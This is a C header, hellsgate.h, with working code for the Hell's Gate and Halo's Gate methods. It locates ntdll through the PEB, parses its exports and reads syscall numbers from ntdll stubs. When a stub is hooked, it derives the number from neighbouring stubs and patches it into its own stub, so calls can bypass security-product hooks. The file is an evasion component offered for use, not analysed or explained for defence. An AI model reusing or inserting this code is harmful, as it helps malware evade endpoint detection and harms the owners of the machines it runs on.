/* ===========================================================================
 * hellsgate.h — runtime SSN resolution (Hell's Gate + Halo's Gate fallback)
 * ---------------------------------------------------------------------------
 * For each ntdll export "NtXxx":
 *   1. Walk the PEB -> Ldr -> InMemoryOrderModuleList to find ntdll base.
 *   2. Parse the export directory, find the function RVA.
 *   3. Validate the prologue (4C 8B D1 B8) and lift the 4-byte SSN that
 *      immediately follows the `mov r10, rcx`.
 *   4. If the prologue is hooked (E9 rel32 / FF 25 jmp), walk neighbours in
 *      address order: SSN is sorted, so SSN = neighbour_ssn +/- index_delta.
 *   5. Patch the SSN into our own stub so `syscall` executes the real gate.
 * ======================================================================== */
#ifndef HELLSGATE_H
#define HELLSGATE_H

#include <windows.h>
#include <winternl.h>

typedef struct _PEB_LDR_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID   DllBase;
    PVOID   EntryPoint;
    ULONG   SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} PEB_LDR_ENTRY, *PPEB_LDR_ENTRY;

/* Walk PEB->Ldr and return the base address of the module named `module_unicode`. */
static PVOID get_module_base_w(const wchar_t *module_name)
{
#if defined(_MSC_VER)
    PPEB peb = (PPEB)__readgsqword(0x60);
#else
    PPEB peb;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(peb));
#endif
    if (!peb || !peb->Ldr) return NULL;

    LIST_ENTRY *head = &peb->Ldr->InMemoryOrderModuleList;
    for (LIST_ENTRY *e = head->Flink; e != head; e = e->Flink) {
        PPEB_LDR_ENTRY ent = CONTAINING_RECORD(e, PEB_LDR_ENTRY, InMemoryOrderLinks);
        if (!ent->BaseDllName.Buffer) continue;
        /* case-insensitive compare against the requested module */
        const wchar_t *a = ent->BaseDllName.Buffer;
        const wchar_t *b = module_name;
        BOOL same = TRUE;
        while (*a && *b) {
            wchar_t ca = (*a >= L'A' && *a <= L'Z') ? *a + 32 : *a;
            wchar_t cb = (*b >= L'A' && *b <= L'Z') ? *b + 32 : *b;
            if (ca != cb) { same = FALSE; break; }
            a++; b++;
        }
        if (same && *a == 0 && *b == 0) return ent->DllBase;
    }
    return NULL;
}

/* Resolve an export RVA from a module base via its export directory. */
static PVOID get_export(PVOID base, const char *name)
{
    if (!base) return NULL;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE *)base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;

    IMAGE_DATA_DIRECTORY ed = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!ed.VirtualAddress || !ed.Size) return NULL;

    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)((BYTE *)base + ed.VirtualAddress);
    DWORD *names    = (DWORD *)((BYTE *)base + exp->AddressOfNames);
    WORD  *ordinals = (WORD  *)((BYTE *)base + exp->AddressOfNameOrdinals);
    DWORD *funcs    = (DWORD *)((BYTE *)base + exp->AddressOfFunctions);

    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        const char *fn = (const char *)base + names[i];
        const char *p = fn, *q = name;
        while (*p && *q && *p == *q) { p++; q++; }
        if (*p == 0 && *q == 0)
            return (BYTE *)base + funcs[ordinals[i]];
    }
    return NULL;
}

/* Pull an SSN out of a clean ntdll stub. Returns -1 if the prologue is hooked. */
static int ssn_from_stub(PBYTE fn)
{
    if (!fn) return -1;
    /* 4C 8B D1 B8          mov r10, rcx ; mov eax, imm32 */
    if (fn[0] == 0x4C && fn[1] == 0x8B && fn[2] == 0xD1 && fn[3] == 0xB8)
        return *(int *)(fn + 4);
    return -1;
}

/* Hell's Gate: exact SSN. Halo's Gate: derive from an unhooked neighbour. */
static int resolve_ssn(const char *nt_name)
{
    PVOID ntdll = get_module_base_w(L"ntdll.dll");
    if (!ntdll) return -1;

    PBYTE fn = (PBYTE)get_export(ntdll, nt_name);
    if (!fn) return -1;

    int ssn = ssn_from_stub(fn);
    if (ssn >= 0) return ssn;

    /* 0x20 = sizeof a typical ntdll syscall stub; scan outwards in both dirs */
    for (int delta = 1; delta <= 500; delta++) {
        int up = ssn_from_stub(fn + (delta * 0x20));
        if (up >= 0) return up - delta;

        int down = ssn_from_stub(fn - (delta * 0x20));
        if (down >= 0) return down + delta;
    }
    return -1;
}

/* Patch the SSN into our own stub; the `mov eax,` imm32 sits at +5. */
static BOOL patch_stub(PVOID stub, int ssn)
{
    if (!stub || ssn < 0) return FALSE;
    *(int *)((BYTE *)stub + 5) = ssn;
    return TRUE;
}

#endif /* HELLSGATE_H */
